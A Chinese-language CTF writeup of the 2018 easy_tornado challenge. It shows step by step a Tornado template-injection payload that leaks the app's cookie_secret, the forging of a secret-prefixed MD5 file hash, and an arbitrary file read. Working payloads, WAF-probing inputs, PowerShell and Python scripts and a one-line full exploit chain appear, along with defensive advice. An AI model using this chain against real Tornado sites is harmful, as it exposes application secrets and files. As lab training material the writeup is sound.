---
title: "【web】 护网杯2018-easy_tornado 模板注入取 secret 造 hash"
date: 2026-12-27 16:40:00
tags:
  - CTF
  - Tornado
  - SSTI模板注入
  - 哈希伪造
  - 信息泄露
categories: buuctf-CTF-web
---

# [护网杯 2018] easy_tornado — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | 护网杯 2018（本题打的是 CTF2 镜像） |
| 题目名称 | easy_tornado |
| 分类 | WEB / Python / 模板注入 |
| 难度 | 简单（1 分，1662 人解出） |
| 考点 | Tornado SSTI 读 `handler.settings` 泄露 `cookie_secret` → 按 `md5(secret+md5(filename))` 伪造 filehash → 任意文件读取 |
| 靶机地址 | `https://xxxx.env.ctf2.wetolink.com/`（动态，每场不同，带 15 分钟倒计时） |
| 工具 | 浏览器 / curl.exe（PowerShell）/ Python 3 |
| 平台标签 | WEB / Python / 模板注入 |

## 二、考点判断

首页没有任何表单，只有三个文件入口，点开各返回一行文本：

| 入口 | 页面回显 | 给出的信息 |
|---|---|---|
| `/file?filename=/flag.txt&filehash=4ef83f14ed27941d7a85808f60389060` | `flag in /fllllllllllllag` | 目标路径 |
| `/file?filename=/welcome.txt&filehash=bc9b59578ad77e69750c61c87716ea24` | `render` | **提示走模板渲染** |
| `/file?filename=/hints.txt&filehash=53bbdbd3f134451362a798e95cb9a2e8` | `md5(cookie_secret+md5(filename))` | `/file` 的校验算法 |

三条线索拼起来，攻击面就清楚了：

1. `/file` 先用 `filehash` 校验再读文件，校验值 **由 `cookie_secret` 参与计算**——拿不到 secret 就读不到 `/fllllllllllllag`。
2. `welcome.txt` 那个 `render` 是在明说"这站用模板渲染页面"，配合题目分类里的"模板注入"，指向 **Tornado SSTI**。
3. Tornado 的 SSTI 有一个比 `__class__` 链好使得多的口子：`handler.settings` 直接指向 `self.application.settings`，**应用配置字典全在里面，`cookie_secret` 就是它的一个键**。

所以这是一道"先读配置 → 再本地算哈希 → 最后读文件"的串联题，全程不需要爆破、不需要绕验证码。

## 三、解题过程（实录）

### Step 1：先确认/error 存在注入

Tornado 的默认错误页会把用户传入的 `msg` 丢进模板里渲染，这是本题唯一的注入点：

```powershell
curl.exe -s -g "https://<靶机地址>/error?msg={{7}}"
```

回显 `7` → 表达式被求值，SSTI 成立。

**`-g` 不能省**：curl 把 `{}` 当 URL 通配符，不加 `-g` 会在本地展开成一堆 URL，表现为"请求根本没按原样发出去"。

顺手做一组对照，看看 WAF 拦什么：

| 载荷 | 回显 | 结论 |
|---|---|---|
| `{{7}}` | `7` | 花括号放行 |
| `{{7*7}}` | `ORZ` | `*` 被拦 |
| `${7*3}` | `ORZ` | `*` 被拦 |
| `{{"\'()*-/=[\]_\|}}` | `ORZ` | 这批符号基本都在黑名单里 |

黑名单大致是 `_ % ' ( ) * - = [ ] |`。这一条很关键：**`__class__`、`__mro__`、`__subclasses__` 这类经典链全部因为下划线被掐死**，只能走不含 `_` 的路径——`handler.settings` 正好一个下划线都没有。

### Step 2：读 cookie_secret

```powershell
$u = "https://<靶机地址>/error?msg={{handler.settings}}"
$r = curl.exe -s -g $u
$r
```

真实回显（原样）：

```html
<html>
<head>
<style>body{font-size: 30px;}</style>
</head>
<body>{&#39;autoreload&#39;: True, &#39;compiled_template_cache&#39;: False, &#39;cookie_secret&#39;: &#39;b31ccce7-96e8-4bbc-b517-ab8015931799&#39;}</body>
</html>
```

`cookie_secret = b31ccce7-96e8-4bbc-b517-ab8015931799`。

**为什么 `handler.settings` 能读到配置**：`handler` 在模板里就是当前的 `RequestHandler` 实例，而 Tornado 源码里 `RequestHandler.settings` 是 `self.application.settings` 的别名，`cookie_secret`（以及 `autoreload`、`compiled_template_cache` 等）就存在这个字典里。它本来是给开发者调试用的便利对象，一旦模板可控就变成配置泄露。

> 注意回显是 **HTML 转义后**的：单引号变成了 `&#39;`。想用正则从回显里抠 secret，必须按转义实体匹配，或者先 `HtmlDecode` 再匹配，否则正则一条都匹配不上（我第一发就是这么空手而归的，详见踩坑表）。

### Step 3：本地算 filehash

算法是两层 MD5，**内层结果要以小写 hexdigest 字符串的形式参与外层拼接**，不是原始字节：

```
g = md5(filename)                  # 32 位小写 hex
filehash = md5(cookie_secret + g)  # 注意 g 是字符串，直接字符串拼接
```

PowerShell（纯本地算，不外传）：

```powershell
$secret = 'b31ccce7-96e8-4bbc-b517-ab8015931799'
$fn     = '/fllllllllllllag'

$g = (& { $a=[Security.Cryptography.MD5]::Create(); ($a.ComputeHash([Text.Encoding]::UTF8.GetBytes($fn)) | %{$_.ToString('x2')}) -join '' })
$h = (& { $a=[Security.Cryptography.MD5]::Create(); ($a.ComputeHash([Text.Encoding]::UTF8.GetBytes($secret + $g)) | %{$_.ToString('x2')}) -join '' })
"md5(filename) = $g"
"filehash      = $h"
```

输出：

```
md5(filename) = 3bf9f6cf685a6dd8defadabfb41a03a1
filehash      = 7557c917fccd1239f1ccd9b8555f7486
```

**这一步必须带自校验，别裸算**。本题天然给了三个校验锚点——首页那三个链接的 filehash 就是用同一个 secret 算出来的，拿同一套代码回算，能一致才说明 secret 真、算法对、路径没打错：

| filename | 我算出的 filehash | 页面原值 | 结果 |
|---|---|---|---|
| `/hints.txt` | `53bbdbd3f134451362a798e95cb9a2e8` | `53bbdbd3f134451362a798e95cb9a2e8` | ✅ |
| `/welcome.txt` | `bc9b59578ad77e69750c61c87716ea24` | `bc9b59578ad77e69750c61c87716ea24` | ✅ |
| `/flag.txt` | `4ef83f14ed27941d7a85808f60389060` | `4ef83f14ed27941d7a85808f60389060` | ✅ |
| `/fllllllllllllag` | `7557c917fccd1239f1ccd9b8555f7486` | — | 待用 |

三个全中，目标路径的 hash 就可信了。这一步比"直接请求然后看报错"省事得多：hash 错了 `/file` 只回一个 `Error`，什么信息都不给你。

另外单看内层也有个锚点：`md5('/fllllllllllllag')` 必须等于 `3bf9f6cf685a6dd8defadabfb41a03a1`。这个值不对，八成是 `l` 的个数数错了（`f` 和 `ag` 之间是 **12 个小写字母 l**，整个路径长 16 字节）。

### Step 4：取 flag

```powershell
curl.exe -s -g "https://<靶机地址>/file?filename=/fllllllllllllag&filehash=7557c917fccd1239f1ccd9b8555f7486"
```

真实回显：

```
/fllllllllllllag<br>CTF2{fa509c66-d927-48fe-8177-790a6a802584}
```

`/file` 把 `filename` 也回显在了内容前面（中间夹一个 `<br>`），顺手证明了服务端确实读到了这个路径。种子值到手，原样提交。

### 过关路线回顾

```
首页三个文件 → flag.txt(目标路径) / welcome.txt(render=SSTI) / hints.txt(算法)
  │
  ▼  /error?msg={{7}} → 7，SSTI 成立；WAF 拦 _ % ' ( ) * - = [ ] |
  ▼  /error?msg={{handler.settings}} → 配置字典泄露 cookie_secret
  ▼  本地：md5(secret + md5('/fllllllllllllag'))，三点自校验过
  ▼  /file?filename=/fllllllllllllag&filehash=7557c917...
  ▼  flag
```

## 四、完整直通命令

拿到 secret 之后，从算哈希到取 flag 一气呵成（把 `<靶机地址>` 换掉即可）：

```powershell
$h1   = 'https://<靶机地址>'
$fn   = '/fllllllllllllag'
$sec  = 'b31ccce7-96e8-4bbc-b517-ab8015931799'

$g = (& { $a=[Security.Cryptography.MD5]::Create(); ($a.ComputeHash([Text.Encoding]::UTF8.GetBytes($fn)) | %{$_.ToString('x2')}) -join '' })
$h = (& { $a=[Security.Cryptography.MD5]::Create(); ($a.ComputeHash([Text.Encoding]::UTF8.GetBytes($sec + $g)) | %{$_.ToString('x2')}) -join '' })
"$g / $h"

curl.exe -s -g "$h1/file?filename=$fn&filehash=$h"
```

全链路（含取 secret）一行版：

```powershell
$b = 'https://<靶机地址>'
$r = curl.exe -s -g "$b/error?msg={{handler.settings}}"
$t = [System.Net.WebUtility]::HtmlDecode($r)
$sec = [regex]::Match($t, "cookie_secret':\s*'([^']+)'").Groups[1].Value
$fn = '/fllllllllllllag'
$g = (& { $a=[Security.Cryptography.MD5]::Create(); ($a.ComputeHash([Text.Encoding]::UTF8.GetBytes($fn)) | %{$_.ToString('x2')}) -join '' })
$h = (& { $a=[Security.Cryptography.MD5]::Create(); ($a.ComputeHash([Text.Encoding]::UTF8.GetBytes($sec + $g)) | %{$_.ToString('x2')}) -join '' })
curl.exe -s -g "$b/file?filename=$fn&filehash=$h"
```

判读表：

| 回显 | 含义 | 处理 |
|---|---|---|
| `ORZ` | 撞上 WAF 黑名单 | 去掉 `_ % ' ( ) * - = [ ] \|` 再拼载荷 |
| `{{7}}` 原样回显 `{{7}}` | 该参数没进模板 | 检查是否敲成 `/error?msg=`；或页面改用了原样输出 |
| 500 Internal Server Error | 表达式求值异常 | 换更保守的表达式，别用 `{{config}}` 这类会炸的对象 |
| `/file` 返回 `Error` | filehash 对不上 | 按 Step 3 的三个锚点回算，别盲猜 |
| 回显里出现 `CTF2{…}` | 收工 | ✅ 原样提交 |

## 五、踩坑记录（本次真实踩的）

| 现象 | 原因 | 解决 |
|---|---|---|
| `[regex]::Match($r, "cookie_secret':\s*'([^']+)'")` 返回空 | 页面把模板输出做了 **HTML 转义**，`'` 变成了 `&#39;`，原文里不存在字面单引号 | 按 `cookie_secret&#39;: &#39;([^&]+)&#39;` 匹配，或先 `[System.Net.WebUtility]::HtmlDecode($r)` 再匹配 |
| `curl` 请求发出去但行为诡异 | `{}` 被 curl 当 URL 通配符展开 | 加 `-g`（`--globoff`） |
| `{{7*7}}` 一直回 `ORZ`，误以为没注入 | WAF 黑名单拦 `_ % ' ( ) * - = [ ] \|`，乘法号在列 | 用不含黑名单字符的表达式，如 `{{7}}`；正好 `handler.settings` 无下划线 |
| `__class__` / `__subclasses__` 一类链全废 | 下划线被拦 | 本题不需要这条链，`handler.settings` 直接拿配置 |
| 算出的 hash 一直错，`/file` 只回 `Error` | 路径里 `l` 与 `1` 视觉上极像，手打易错；另外外层 MD5 的输入必须是内层的 **hex 字符串** | 从页面原样复制路径；用 `md5('/fllllllllllllag')=3bf9f6cf…` 与首页三个 filehash 做锚点自校验 |
| 打完一轮环境突然失效 | 靶机 15 分钟倒计时销毁；重启后 `cookie_secret` 重生成 | 取 secret → 算 hash → 取 flag 连着做，别中间去写笔记 |
| 差点把 `cookie_secret` 当 flag 提交 | 本题 `cookie_secret` 和 flag **都是 UUID 形态**，天然像诱饵 | flag 只认 `/file` 返回体里 `CTF2{…}` 括起来的那一段 |

## 六、知识点总结

### 1. Tornado 的 SSTI 与 `handler.settings`

Tornado 模板里能直接访问几个"快捷对象"，最有用的两个：

| 对象 | 指向 | 能干什么 |
|---|---|---|
| `handler` | 当前 `RequestHandler` 实例 | `handler.settings` → `self.application.settings` |
| `settings` / `handler.application.settings` | 应用配置字典 | 读 `cookie_secret`、`debug`、`autoreload` 等 |

因为 `RequestHandler.settings` 在源码里就是 `self.application.settings` 的别名，模板渲染上下文一旦可控，整个应用配置就跟着泄露。**这是 Tornado 特有的、比 `__class__` 链短得多的路径**，而且不含下划线，正好绕过本地的字符黑名单——WAF 拦符号不等于拦住了注入面。

顺带一个识别习惯：看到 `"render"` 这种单行提示、看到 URL 里有 `msg=` / `error?` 这类参数，先想服务端模板渲染；Tornado/Flask/Jinja2 的探测顺序都是先 `{{7*7}}` 判求值，再找配置对象。

### 2. 这题的本质：secret-prefix MAC 泄露

`md5(cookie_secret + md5(filename))` 是典型的 **secret 前置拼接 MAC**。它有两个层面的问题：

- **能用一次就废**：校验值本身是"secret 参与的运算结果"，攻击者拿不到 secret 也能离线爆破（secret 短则字典秒破），而本题更直接——secret 被模板注入读出来了。
- **理论上有长度扩展**：`md5(secret||m)` 这类结构在不知道 secret 的情况下也能算出 `md5(secret||m||padding||x)`（HashPump 一类）。但本题消息端只能是 `md5(filename)` 这个 **定长 32 字节** 的摘要，攻击者无法让某个 filename 的 md5 恰好等于构造出来的长串，所以长度扩展这条路走不通，只能回到"泄露 secret"。分清"理论上存在"和"这道题能不能用"，比背工具名重要。

正确做法是 **HMAC**：`hmac.new(secret, msg, sha256).hexdigest()`，并且比较时用 `hmac.compare_digest` 防时序侧信道。

### 3. 防御视角

- 模板里永远不要渲染用户可控的原始字符串；Tornado 里给 `{{ }}` 加 `{% raw %}` 之外，更稳的是把用户输入当数据传参而不当模板源码（本题正是把 `msg` 直接丢进模板渲染）。
- 配置对象不该暴露给模板上下文；`debug=True` / `autoreload=True` 在线上就是配置泄露的放大器（本题回显里这两个都是 `True`）。
- 文件读取接口用**白名单**（固定目录 + `os.path.realpath` 校验前缀），比"用 hash 校验文件名"可靠得多——hash 方案一旦 secret 泄露就全线失守，而白名单不会因为一个配置项泄露而崩。
- 字符黑名单式 WAF 只能提高成本，不能构成边界：本题拦了 `_`，照样从 `handler.settings` 进去。

### 4. 哈希类校验的通用打法（可复用）

1. 先判断参与运算的三要素：**谁参与、顺序、内层是字节还是 hex 字符串**。
2. 找页面里"同一算法生成的已知样本"当锚点（本题就是首页三个 filehash），用它们反向验证自己的实现，一致了再去打目标。
3. 中间量单独设锚点（`md5(filename)` 的值），能定位"是路径打错还是算法写错"。
4. 全程本地算，不把 flag 路径、secret 往在线 hash 站贴。

## 七、Flag

```
CTF2{fa509c66-d927-48fe-8177-790a6a802584}
```

（按平台实际提交值为准；`cookie_secret` 是 `b31ccce7-96e8-4bbc-b517-ab8015931799`，别拿它交）

---

## 附录 A：复现脚本（零依赖）

Python 版（等价实现，便于交叉复算）：

```python
import hashlib

def h(s: str) -> str:
    return hashlib.md5(s.encode("utf-8")).hexdigest()

secret = "b31ccce7-96e8-4bbc-b517-ab8015931799"   # 来自 /error?msg={{handler.settings}}
known = {
    "/hints.txt":   "53bbdbd3f134451362a798e95cb9a2e8",
    "/welcome.txt": "bc9b59578ad77e69750c61c87716ea24",
    "/flag.txt":    "4ef83f14ed27941d7a85808f60389060",
}

for fn in list(known) + ["/fllllllllllllag"]:
    g = h(fn)
    fh = h(secret + g)
    if fn in known:
        assert fh == known[fn], f"锚点不一致: {fn}"
    print(fn, g, fh)
```

输出（与页面一致，锚点全部通过）：

```
/hints.txt       6718cdb87bbfdf01834d2ff058dfc77a 53bbdbd3f134451362a798e95cb9a2e8
/welcome.txt     89aebe7e1c82925a8896b18ed6bd3335 bc9b59578ad77e69750c61c87716ea24
/flag.txt        40dfb7391c19a66939e6b6f4e9898804 4ef83f14ed27941d7a85808f60389060
/fllllllllllllag 3bf9f6cf685a6dd8defadabfb41a03a1 7557c917fccd1239f1ccd9b8555f7486
```

## 附录 B：真实交互原文（终端 transcript）

```
PS C:\Users\86133> $u = "https://<靶机地址>/error?msg={{handler.settings}}"
PS C:\Users\86133> $r = curl.exe -s -g $u
PS C:\Users\86133> $r
<html>
<head>
<style>body{font-size: 30px;}</style>
</head>
<body>{&#39;autoreload&#39;: True, &#39;compiled_template_cache&#39;: False, &#39;cookie_secret&#39;: &#39;b31ccce7-96e8-4bbc-b517-ab8015931799&#39;}</body>
</html>
PS C:\Users\86133> [regex]::Match($r, "cookie_secret':\s*'([^']+)'").Groups[1].Value
                      <-- 空值：页面已把 ' 转义成 &#39;
PS C:\Users\86133> $secret = Read-Host "粘贴 cookie_secret"
粘贴 cookie_secret: b31ccce7-96e8-4bbc-b517-ab8015931799
PS C:\Users\86133> $fn = '/fllllllllllllag'
PS C:\Users\86133> $g = (& { $a=[Security.Cryptography.MD5]::Create(); ($a.ComputeHash([Text.Encoding]::UTF8.GetBytes($fn)) | %{$_.ToString('x2')}) -join '' })
PS C:\Users\86133> $h = (& { $a=[Security.Cryptography.MD5]::Create(); ($a.ComputeHash([Text.Encoding]::UTF8.GetBytes($secret + $g)) | %{$_.ToString('x2')}) -join '' })
PS C:\Users\86133> "md5(filename) = $g"
md5(filename) = 3bf9f6cf685a6dd8defadabfb41a03a1
PS C:\Users\86133> "filehash      = $h"
filehash      = 7557c917fccd1239f1ccd9b8555f7486
PS C:\Users\86133> curl.exe -s -g "https://<靶机地址>/file?filename=/fllllllllllllag&filehash=$h"
/fllllllllllllag<br>CTF2{fa509c66-d927-48fe-8177-790a6a802584}
```

> 终端里 `$fn` 那行看着像一串 `1`，实际是 **12 个小写字母 `l`**；`md5(filename)=3bf9f6cf…` 这个锚点已经证明路径没打错。
